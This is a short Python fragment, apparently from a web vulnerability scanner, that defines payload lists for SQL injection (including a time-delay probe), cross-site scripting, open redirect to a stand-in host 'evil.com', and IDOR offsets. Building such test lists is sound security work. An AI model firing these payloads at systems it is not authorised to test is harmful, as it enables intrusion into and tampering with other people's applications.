SQLI_PAYLOADS = [
    "' OR '1'='1",
    "'; WAITFOR DELAY '0:0:5'--",
    "\" OR \"1\"=\"1",
]

XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "\"><svg/onload=alert(1)>",
]

OPEN_REDIRECT_PAYLOADS = [
    "https://example.com",
    "///evil.com",
]

IDOR_NUMERIC_OFFSETS = [-1, 1, 10]

